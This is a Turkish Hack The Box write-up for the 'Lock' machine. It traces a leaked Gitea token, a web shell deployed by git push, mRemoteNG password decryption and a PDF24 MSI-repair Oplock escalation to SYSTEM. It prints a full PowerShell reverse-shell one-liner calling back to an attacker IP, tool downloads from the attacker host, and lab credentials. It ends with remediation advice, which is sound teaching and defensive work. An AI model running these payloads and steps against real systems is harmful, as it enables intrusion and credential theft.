---
title: "Hack The Box — Lock Writeup"
date: "2026-12-05"
tags: ["Gitea", "Credential Leakage", "CI/CD Abuse", "mRemoteNG Decrypt", "MSI Repair", "Oplock", "Privilege Escalation", "CRTP"]
excerpt: "Gitea üzerinde barındırılan açık kaynak kodunda sızdırılmış bir Personal Access Token ile özel bir reponun ele geçirilmesi, bu repoya push edilen bir .aspx web shell'in CI/CD senkronizasyonu yoluyla canlı IIS sitesine yayılması, kullanıcı dizininde bulunan şifreli bir mRemoteNG yapılandırma dosyasının kırılarak ikinci kullanıcıya RDP ile geçilmesi ve son olarak PDF24 Creator'ın MSI onarım (repair) işleminin bir Oplock (dosya kilidi) yarış durumuyla istismar edilerek NT AUTHORITY\\SYSTEM yetkisi kazanılması."
read: "14 dk"
---

## 1. Executive Summary

Bu değerlendirmede `Lock` (`lock.vl`) ortamındaki hedef sunucuya karşı, kimlik doğrulaması gerektirmeyen bir **Gitea (Git hosting) servisi** üzerinden başlanmış ve sunucuda **NT AUTHORITY\SYSTEM** yetkisi elde edilerek test tamamlanmıştır.

Saldırı zinciri, `3000/tcp` üzerinde çalışan **Gitea** platformundaki herkese açık bir repoda (`dev-scripts`) yapılan kaynak kod incelemesiyle başlamıştır. `repos.py` dosyasında sabit kodlanmış (hardcoded) bir **Gitea Personal Access Token** bulunmuş; bu token, Gitea API'si üzerinden kullanıcının **özel (private)** `website` reposuna erişim sağlamıştır. Bu repo klonlanmış, içine bir **.aspx web shell** eklenip push edilmiştir; reponun canlı IIS sitesiyle senkronize olması (CI/CD benzeri bir dağıtım mekanizması) sayesinde web shell kısa süre içinde `http://<hedef>/cmdasp.aspx` adresinde erişilebilir hale gelmiş ve **`lock\ellen.freeman`** bağlamında komut çalıştırma imkânı elde edilmiştir.

Elde edilen kabuktan, `ellen.freeman` kullanıcısının `Documents` dizininde bir **mRemoteNG** yapılandırma dosyası (`config.xml`) bulunmuş; bu dosyadaki şifreli RDP kimlik bilgisi kırılarak **`Gale.Dekarios`** kullanıcısının düz metin parolası elde edilmiştir. Bu parolayla RDP üzerinden `Gale.Dekarios` olarak oturum açılmış (User Flag). Sistemde kurulu **PDF24 Creator 11.15.1** yazılımının MSI onarım (repair) işleminin, bir **Oplock (opportunistic lock)** yarış durumu ile istismar edilebildiği tespit edilmiş; bu teknik kullanılarak SYSTEM ayrıcalığıyla çalışan bir sürecin açtığı dosya seçme penceresi üzerinden `cmd.exe` başlatılarak **NT AUTHORITY\SYSTEM** yetkisine ulaşılmıştır (Root Flag).

**Kritiklik:** Kritik — zincir boyunca hiçbir açık (0-day) kullanılmadan, yalnızca **kaynak kodunda sızdırılmış bir erişim token'ı, denetimsiz bir CI/CD dağıtım mekanizması, zayıf şekilde korunan bir parola yöneticisi dosyası ve yamalanmamış bir üçüncü parti kurulum paketi (MSI)** üzerinden sunucunun tamamı ele geçirilmiştir.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `LOCK` (`lock.vl` / `Lock`) |
| IP | `10.129.234.64` |
| Domain | `Lock` (NetBIOS: `LOCK`) |
| Kritik Servisler | HTTP (80, IIS 10.0), SMB (445), Gitea (3000), RDP (3389) |
| Başlangıç Erişimi | Yok (unauthenticated → Gitea public repo kaynak kodu incelemesi) |

---

## 3. Cyber Kill Chain Özeti

| # | Aşama | Ne Yapıldı | Detay |
|---|---|---|---|
| 1 | **Keşif (Reconnaissance)** | Nmap ile port taraması yapıldı: 80 (IIS), 445 (SMB), 3000 (Gitea), 3389 (RDP). Port 80'de `ffuf` ile yapılan dizin taramasında ek bir saldırı yüzeyi bulunamadı; odak Gitea servisine kaydırıldı. | §5.1 – §5.2 |
| 2 | **Silahlandırma (Weaponization)** | Gitea'daki herkese açık `dev-scripts` reposunun `repos.py` dosyasında sabit kodlanmış bir Personal Access Token bulundu. Bu token, Gitea API'si üzerinden kullanıcının tüm repolarını (özel olanlar dahil) listelemek için kullanıldı. | §5.3 – §5.4 |
| 3 | **Saldırı / Teslimat (Delivery & Exploitation)** | Token ile özel `website` reposu klonlandı, içine bir `.aspx` web shell eklenip commit + push edildi. Reponun canlı IIS sitesine otomatik senkronize olması sayesinde web shell yayına girdi ve tarayıcı üzerinden tetiklenerek **`lock\ellen.freeman`** bağlamında ilk komut çalıştırma noktası elde edildi. | §5.5 – §5.6 |
| 4 | **Kimlik Bilgisi Hırsızlığı & Yanal Hareket** | `ellen.freeman`'ın `Documents` dizininde bulunan mRemoteNG yapılandırma dosyasındaki (`config.xml`) şifreli RDP kaydı kırılarak **`Gale.Dekarios`** kullanıcısının düz metin parolası elde edildi; bu kimlik bilgisiyle RDP üzerinden ikinci kullanıcıya geçildi (User Flag). | §5.7 – §5.8 |
| 5 | **Yetki Yükseltme (Privilege Escalation)** | Sistemde kurulu **PDF24 Creator 11.15.1**'in MSI onarım işleminin (`msiexec /fa`) SYSTEM bağlamında çalıştığı tespit edildi. Bir Oplock aracı (`SetOpLock.exe`) ile bu SYSTEM sürecinin bir dosya işlemi askıya alınarak, açılan bir dosya seçme penceresi üzerinden SYSTEM yetkisiyle `cmd.exe` başlatıldı. | §5.9 |
| 6 | **Final (Actions on Objectives)** | Elde edilen SYSTEM kabuğuyla `Administrator` masaüstündeki root flag okundu. | §5.10 |

---

## 4. Attack Narrative (Saldırı Zinciri Diyagramı)

```text
[nmap] → 80 (IIS), 445 (SMB), 3000 (Gitea), 3389 (RDP)
      │
      ▼
[ffuf /] → .git dizini kısmen görünür (500) ama veri çıkarılamadı, ek bir yüzey yok
      │
      ▼
[Gitea :3000 — Explore] → ellen.freeman/dev-scripts (public) → repos.py
      │ PERSONAL_ACCESS_TOKEN sızıntısı
      ▼
[Gitea API — /user/repos] → ellen.freeman/website (private repo) keşfedildi
      │
      ▼
[git clone (token ile)] → website reposu klonlandı
      │ cmdasp.aspx web shell eklendi → commit + push
      ▼
[CI/CD / Deploy senkronizasyonu] → webshell canlı IIS wwwroot'a yayıldı
      │
      ▼
[http://<hedef>/cmdasp.aspx] → RCE: lock\ellen.freeman
      │ PowerShell reverse shell tetiklendi
      ▼
[Reverse Shell] → lock\ellen.freeman
      │ Documents\config.xml → mRemoteNG şifreli RDP kaydı (Gale.Dekarios)
      ▼
[mremoteng_decrypt.py] → Gale.Dekarios parolası çözüldü
      │
      ▼
[RDP — Gale.Dekarios] → USER FLAG
      │ PDF24 Creator 11.15.1 kurulu tespit edildi
      ▼
[SetOpLock.exe + msiexec /fa (MSI Repair)] → Oplock yarış durumu
      │ Legacy console + Ctrl+O dosya aç penceresi → cmd.exe (SYSTEM)
      ▼
[SYSTEM Shell] → ROOT FLAG
```

---

## 5. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 5.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.234.64 -oN nmap.txt
```

```text
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Lock - Index
|_http-server-header: Microsoft-IIS/10.0
445/tcp  open  microsoft-ds?
3000/tcp open  http          Golang net/http server
|_http-title: Gitea: Git with a cup of tea
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: LOCK
|   NetBIOS_Domain_Name: LOCK
|   NetBIOS_Computer_Name: LOCK
|   DNS_Domain_Name: Lock
|   DNS_Computer_Name: Lock
|   Product_Version: 10.0.20348
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Gözlem:** `3000/tcp`'de bir **Gitea** (Git hosting) instance'ı çalışıyor — bu, saldırı yüzeyine kaynak kod deposu/geliştirme altyapısı ekliyor. Böyle servisler neredeyse her zaman commit geçmişinde veya kod içinde unutulmuş kimlik bilgisi barındırabiliyor.

---

### 5.2 Bulgu #1 — Port 80 (IIS) Sınırlı Saldırı Yüzeyi

```bash
ffuf -u http://10.129.234.64/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
```
```text
.git/logs/              [Status: 403, Size: 1233, Words: 73, Lines: 30]
.git                    [Status: 500, Size: 1208, Words: 70, Lines: 30]
assets                  [Status: 301, Size: 151, Words: 9, Lines: 2]
aspnet_client           [Status: 301, Size: 158, Words: 9, Lines: 2]
index.html              [Status: 200, Size: 16054, Words: 3024, Lines: 347]
```

**Not:** `.git` dizininin varlığı görülse de IIS üzerinde 500 hatası dönüyor ve dizin listelemesi/klonlama mümkün olmuyor; bu yol kapalı. Ana sayfadaki tüm bağlantılar yine kendi içinde döndüğünden ek bir keşif noktası bulunamadı. Odak **3000/tcp (Gitea)** servisine kaydırıldı.

---

### 5.3 Bulgu #2 — Gitea Üzerinde Açık Kaynak Kodunda Token Sızıntısı (CWE-798)

Gitea arayüzünde **Explore** sekmesi üzerinden herkese açık repolar listelendi ve `ellen.freeman/dev-scripts` reposunda şu dosyaya ulaşıldı:

```text
http://10.129.234.64:3000/ellen.freeman/dev-scripts/src/branch/main/repos.py
```

Dosyanın commit geçmişinde (2 commit) yapılan incelemede, bir önceki sürümde şu satırların kaldığı görüldü:

```python
PERSONAL_ACCESS_TOKEN = '43ce39bb0bd6bc489284f2905f033ca467a6362f'
url = f'{domain}/api/v1/user/repos'
```

**Neden bu kritik:** Geliştirici, Gitea API'sine erişmek için kullandığı **Personal Access Token**'ı doğrudan kaynak koduna gömmüş ve daha sonra kaldırmış olsa da token, **commit geçmişinde** hâlâ erişilebilir durumda kalmış. Bu token, sahibinin tüm repolarına (özel olanlar dahil) API üzerinden erişim izni taşıyor.

---

### 5.4 Bulgu #3 — Token ile Gitea API Üzerinden Özel Repo Keşfi

```bash
curl http://10.129.234.64:3000/api/v1/user/repos \
  -H "Authorization: Bearer 43ce39bb0bd6bc489284f2905f033ca467a6362f" -s | jq .
```

```json
[
  {
    "name": "dev-scripts",
    "full_name": "ellen.freeman/dev-scripts",
    "private": false
  },
  {
    "name": "website",
    "full_name": "ellen.freeman/website",
    "private": true,
    "language": "CSS",
    "size": 7370
  }
]
```

**Etki:** Token, `dev-scripts` dışında daha önce bilinmeyen, **özel (private)** bir `website` reposunu da açığa çıkardı. `CSS` dili ve boyutu, bu reponun muhtemelen canlı web sitesinin kaynağı olduğuna işaret ediyor.

---

### 5.5 Bulgu #4 — Git Push ile Web Shell Dağıtımı (CI/CD Suistimali)

**Adım 1 — Token ile `website` reposunu klonla:**

```bash
git clone http://43ce39bb0bd6bc489284f2905f033ca467a6362f@10.129.234.64:3000/ellen.freeman/website.git
cd website
```

**Neden bu çalışıyor:** Gitea, HTTP clone URL'sinin kullanıcı adı kısmına bir Personal Access Token yerleştirilmesine izin veriyor; bu token, parola istemeden doğrudan kimlik doğrulama sağlıyor.

**Adım 2 — Hazır bir .aspx web shell'i repoya ekle:**

```bash
cp /usr/share/webshells/aspx/cmdasp.aspx .
```

**Adım 3 — Git kimliğini ayarla ve değişikliği push et:**

```bash
git config --global user.email "ellen@lock.vl"
git config --global user.name "ellen.freeman"
git add cmdasp.aspx
git commit -m "added shell"
git push
```

**Neden bu kritik:** `website` reposu, canlı IIS sitesinin içeriğiyle senkronize bir dağıtım hattına (CI/CD benzeri bir otomatik yayınlama mekanizması) bağlı. Repoya push edilen her değişiklik, kısa bir gecikmeyle doğrudan `C:\inetpub\wwwroot` (veya eşdeğeri) dizinine yansıyor — bu da reponun kendisinin, kaynak kod deposundan çok **doğrudan bir uzaktan kod çalıştırma kanalı** olduğu anlamına geliyor.

**Adım 4 — Birkaç saniye bekleyip web shell'i tetikle:**

```text
http://10.129.234.64/cmdasp.aspx
```

Web shell arayüzüne `whoami` yazıldığında:

```text
lock\ellen.freeman
```

---

### 5.6 İlk Erişim ve Etkileşimli Kabuk

`cmdasp.aspx` yalnızca tek seferlik komut çalıştırmaya izin verdiği için, kalıcı ve etkileşimli bir bağlantı için bir PowerShell reverse shell payload'ı hazırlandı ve web shell üzerinden çalıştırıldı:

**Adım 1 — Kali'de dinleyiciyi başlat:**

```bash
rlwrap nc -lvnp 4444
```

**Adım 2 — Web shell'e aşağıdaki PowerShell one-liner'ı gönder:**

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.24',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.234.64] 60992
whoami
lock\ellen.freeman
```

**Neden bu payload tercih edildi:** Web shell her komutta yeni bir süreç başlatıp kapattığından, `cd` gibi durum bilgisi taşıyan komutlar kalıcı olmuyor. Bu PowerShell soket tabanlı shell ise tek bir sürekli TCP bağlantısı üzerinden çalıştığı için gerçek, etkileşimli bir terminal deneyimi sağlıyor.

---

### 5.7 Bulgu #5 — mRemoteNG Yapılandırma Dosyasında Şifreli Kimlik Bilgisi (CWE-522)

```text
PS C:\Users> dir

d-----        12/27/2023  12:01 PM                Administrator
d-----        12/28/2023  11:36 AM                ellen.freeman
d-----        12/28/2023   6:14 AM                gale.dekarios
```

`ellen.freeman`'ın `Documents` dizininde bir mRemoteNG dışa aktarım dosyası bulundu:

```text
PS C:\Users\ellen.freeman\Documents> type config.xml
```
```xml
<?xml version="1.0" encoding="utf-8"?>
<mrng:Connections xmlns:mrng="http://mremoteng.org" ... EncryptionEngine="AES" BlockCipherMode="GCM" KdfIterations="1000" ...>
    <Node Name="RDP/Gale" Type="Connection" Username="Gale.Dekarios" Domain=""
          Password="TYkZkvR2YmVlm2T2jBYTEhPU2VafgW1d9NSdDX+hUYwBePQ/2qKx+57IeOROXhJxA7CczQzr1nRm89JulQDWPw=="
          Hostname="Lock" Protocol="RDP" Port="3389" />
</mrng:Connections>
```

**Neden bu kritik:** mRemoteNG, bağlantı parolalarını AES-GCM ile şifreler, ancak kullanıcı özel bir ana parola (master password) belirlemediği sürece **sabit, herkesçe bilinen bir anahtar** kullanır. Bu yüzden, dosyanın kendisi ele geçirildiğinde parola kriptografik olarak değil, yalnızca pratik zorluk olarak korunmuş olur.

**Dosyayı Kali'ye aktar ve aleni bir mRemoteNG parola çözücü ile aç:**

```bash
nano config.xml
# (Hedefteki config.xml içeriğini buraya yapıştır ve kaydet)

python3 mremoteng_decrypt.py config.xml
```
```text
Name: RDP/Gale
Hostname: Lock
Username: Gale.Dekarios
Password: ty8wnW9qCKDosXo6
```

---

### 5.8 User Flag (RDP ile İkinci Kullanıcıya Geçiş)

**Kimlik bilgisini doğrula:**

```bash
nxc rdp 10.129.234.64 -u Gale.Dekarios -p 'ty8wnW9qCKDosXo6'
```
```text
RDP         10.129.234.64   3389   LOCK             [+] Lock\Gale.Dekarios:ty8wnW9qCKDosXo6 (Pwn3d!)
```

**RDP ile bağlan:**

```bash
xfreerdp /v:10.129.234.64 /u:Gale.Dekarios /p:ty8wnW9qCKDosXo6 /cert:ignore
```

Masaüstünde doğrudan `user.txt` dosyasına ulaşıldı:

```text
f77d55c0061c18827e0b7531b26629f4
```

---

### 5.9 Bulgu #6 — PDF24 Creator MSI Onarımı (Repair) Üzerinden Oplock İstismarı ile SYSTEM Yetkisi

RDP oturumunda hızlı bir yazılım envanteri çıkarıldı ve `C:\Program Files\PDF24` dizininde **PDF24 Creator** kurulu olduğu görüldü:

```powershell
Get-ChildItem .\pdf24.exe | Format-List VersionInfo
```
```text
FileVersion:      11.15.1
Product:          PDF24 Creator
```

Kurulum paketinin (MSI) sunucuda saklandığı dizin de tespit edildi:

```powershell
dir C:\_install
```
```text
pdf24-creator-11.15.1-x64.msi
```

**Neden bu kritik — konsept:** Windows Installer (`msiexec`), bir paketi **onarma (repair)** işlemi sırasında (`/f` bayrağı) **NT AUTHORITY\SYSTEM** ayrıcalığıyla çalışır ve genellikle kurulum sırasında kullandığı aynı log/yardımcı dosyalara tekrar erişmeye çalışır. Bu dosyalardan birine bir **Oplock (opportunistic lock)** konularak, SYSTEM sürecinin o dosyaya erişmeye çalıştığı an **dondurulabilir**. Bu askıdaki süreç genellikle arka planda SYSTEM yetkisiyle açık kalan bir GUI penceresi (yükleyici arayüzü) bırakır; bu pencere üzerinden bir dosya seçme (Open File) diyaloğuna ulaşılabilirse, oraya `cmd.exe` yazıp çalıştırmak SYSTEM yetkisiyle bir komut satırı açılmasını sağlar.

**Adım 1 — Kali'de `SetOpLock.exe`'yi paylaşıma aç:**

```bash
python3 -m http.server 8000
```

**Adım 2 — Hedefte aracı indir:**

```powershell
iwr http://10.10.14.24:8000/SetOpLock.exe -outfile $env:TEMP\SetOpLock.exe
```

**Adım 3 — PDF24 kurulumunun log dosyasına Oplock koy (bu terminal askıda kalacak, kapatma):**

```powershell
& "$env:TEMP\SetOpLock.exe" "C:\Program Files\PDF24\faxPrnInst.log" r
```
```text
OpLock triggered, hit ENTER to close oplock
```

**Adım 4 — Yeni bir PowerShell/CMD penceresinde MSI onarımını tetikle:**

```powershell
msiexec /fa C:\_install\pdf24-creator-11.15.1-x64.msi
```

**Adım 5 — Askıda kalan SYSTEM penceresinden `cmd.exe` başlat:**

1. Onarım işlemi, `faxPrnInst.log` dosyasına erişmeye çalıştığı anda Oplock tarafından duraklatılır ve genellikle `pdf24-PrinterInstall.exe` başlıklı bir pencere askıda kalır.
2. Pencerenin başlık çubuğuna sağ tıklanıp **Properties** açılır, **"Use legacy console (requires relaunch, affects all consoles)"** seçeneği işaretlenip **OK** ile onaylanır (pencere yeniden başlar).
3. Pencere tekrar açıldığında, içinde **Ctrl+O** tuş kombinasyonu ile bir "Dosya Aç" diyaloğu tetiklenir.
4. Açılan diyalogda dosya adı alanına `cmd.exe` yazılıp Enter'a basılır.

**Önemli not:** Eğer bu adımda varsayılan tarayıcı Internet Explorer ise diyalog SYSTEM bağlamında yeni süreç başlatmaz ve teknik başarısız olur; bu durumda varsayılan tarayıcı Firefox/Chrome olarak değiştirilip adım tekrarlanmalıdır. Firefox/Chrome tabanlı dosya seçme diyaloğu, `cmd.exe` girildiğinde SYSTEM yetkisiyle yeni bir komut satırı başlatır.

```text
C:\Windows\system32> whoami
nt authority\system
```

---

### 5.10 Root Flag

```cmd
type C:\Users\Administrator\Desktop\root.txt
```
```text
4045fe31942a689d451d849a1fa5d42b
```

**Etki:** `SeImpersonate`/UAC gibi ek bir engel olmadan, SYSTEM bağlamında `Administrator`'ın masaüstüne doğrudan erişilebildi.

---

## 6. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Gitea reposunda sabit kodlanmış Personal Access Token | `ellen.freeman`'ın özel (private) reposuna erişim |
| 2 | Repo → canlı site senkronizasyonu (CI/CD) | `.aspx` web shell ile uzaktan kod çalıştırma (User Flag yolu) |
| 3 | mRemoteNG yapılandırma dosyasında zayıf korunan parola | `Gale.Dekarios` kimlik bilgisinin elde edilmesi (User Flag) |
| 4 | PDF24 Creator MSI repair + Oplock LPE | NT AUTHORITY\SYSTEM yetkisi (Root Flag) |

**Genel Sonuç:** Zincirin başlangıcı (bir geliştirme ortamında unutulmuş token) tek başına orta risk taşısa da, denetimsiz bir otomatik dağıtım mekanizmasıyla birleşince doğrudan uzaktan kod çalıştırmaya; ardından zayıf korunan bir parola yöneticisi dosyası ve yamalanmamış bir üçüncü parti yazılım da eklenince **tam sistem ele geçirmeye** kadar ilerledi.

---

## 7. Remediation / Mitigation Önerileri

1. **Sır Yönetimi (Secrets Management):** API token'ları, parolalar gibi hassas veriler kesinlikle kaynak koduna gömülmemeli; ortam değişkenleri veya özel bir secrets manager (HashiCorp Vault, Azure Key Vault vb.) kullanılmalı. Bir sır yanlışlıkla commit edilirse, yalnızca dosyadan silmek yetmez — **commit geçmişinden tamamen temizlenmeli** ve token derhal iptal edilmelidir.
2. **Token Kapsamının Sınırlandırılması:** Gitea/GitHub Personal Access Token'ları, yalnızca ihtiyaç duyulan minimum kapsamla (read-only, belirli repo) oluşturulmalı; bir geliştirme betiğinde kullanılan token'ın tüm özel repolara erişebilmesi önlenmeli.
3. **CI/CD Dağıtım Güvenliği:** Bir Git reposuna yapılan push işleminin doğrudan ve otomatik olarak canlı bir web sunucusuna yansıması riskli bir tasarımdır; dağıtım öncesi inceleme/onay adımı (code review, pull request zorunluluğu), statik kod analizi ve dağıtılacak dosya türlerinin (.aspx, .php gibi çalıştırılabilir içerik) filtrelenmesi uygulanmalı.
4. **Parola Yöneticisi Güvenliği:** mRemoteNG gibi araçlarda **mutlaka özel bir ana parola (master password)** belirlenmeli; varsayılan/sabit şifreleme anahtarına güvenilmemeli. Kurumsal ortamlarda mRemoteNG yerine merkezi, denetlenebilir bir PAM (Privileged Access Management) çözümü tercih edilmeli.
5. **Üçüncü Parti Yazılım Yama Yönetimi:** PDF24 Creator gibi üçüncü parti yazılımlar güncel tutulmalı; MSI tabanlı kurulum paketlerinin "repair" fonksiyonları SYSTEM ayrıcalığıyla çalıştığından, bu paketler güvenlik açısından düzenli olarak gözden geçirilmeli.
6. **Oplock Tabanlı LPE Tekniklerine Karşı İzleme:** SYSTEM bağlamında çalışan bir yükleyici sürecinin beklenmedik şekilde askıda kalması, ardından bir dosya seçme diyaloğu üzerinden `cmd.exe`/`powershell.exe` başlatılması gibi davranışlar Sysmon/EDR üzerinde anomalilere karşı izlenmeli (Event ID 1 — Process Creation, ebeveyn süreç `msiexec.exe` veya ilgili yükleyici penceresi olan `cmd.exe` oluşumları).

---

## 8. Appendix

### A. Kullanılan Araçlar
`nmap`, `ffuf`, `curl` + `jq`, Gitea Web UI/API, `git`, `cmdasp.aspx` (ASP.NET web shell), `rlwrap`/`nc`, PowerShell TCP reverse shell, `mremoteng_decrypt.py`, `nxc (NetExec)`, `xfreerdp`, `SetOpLock.exe`, `msiexec`

### B. Flags

**User Flag:** `f77d55c0061c18827e0b7531b26629f4`
**Root Flag:** `4045fe31942a689d451d849a1fa5d42b`
